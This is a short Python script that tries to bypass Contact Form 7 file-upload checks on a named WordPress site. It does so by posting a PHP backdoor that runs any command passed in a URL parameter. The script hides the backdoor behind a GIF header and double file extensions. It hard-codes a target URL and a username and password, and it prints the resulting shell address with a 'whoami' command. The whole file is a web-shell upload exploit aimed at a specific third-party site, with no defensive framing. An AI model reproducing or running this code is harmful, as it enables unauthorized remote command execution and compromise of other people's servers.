import requests
import mimetypes

def bypass_cf7_upload():
    """Bypass Contact Form 7 file upload restrictions"""
    
    # PHP shell disguised as image
    shell_content = """GIF89a
    <?php 
    // Backdoor shell
    if(isset($_GET['c'])) {
        system($_GET['c']);
    }
    ?>
    """
    
    # Try different MIME types to bypass validation
    mime_types = [
        'image/jpeg',
        'image/png',
        'image/gif',
        'application/octet-stream',
        'text/plain'
    ]
    
    files = {
        'file': ('shell.php.gif', shell_content, 'image/gif'),
        'file2': ('shell.php.png', shell_content, 'image/png'),
        'file3': ('shell.php', shell_content, 'image/jpeg')
    }
    
    data = {
        '_wpcf7': '123',  # Form ID
        '_wpcf7_version': '6.0.6',
        '_wpcf7_unit_tag': 'wpcf7-f123-p456-o1',
        'your-name': 'Hacker',
        'your-email': 'hacker@evil.com'
    }
    
    # Try direct upload to admin-ajax.php
    response = requests.post(
        "https://www.tysons.co.ke/properties/wp-admin/admin-ajax.php",
        auth=('esanya', 'password'),
        data={'action': 'upload'},
        files=files
    )
    
    if response.status_code == 200:
        print("[+] File upload bypass successful!")
        # Extract uploaded file URL
        import re
        match = re.search(r'(https?://[^\s]+\.php)', response.text)
        if match:
            print(f"[+] Shell accessible at: {match.group(1)}?c=whoami")
    
    return response

# Execute upload bypass
bypass_cf7_upload()
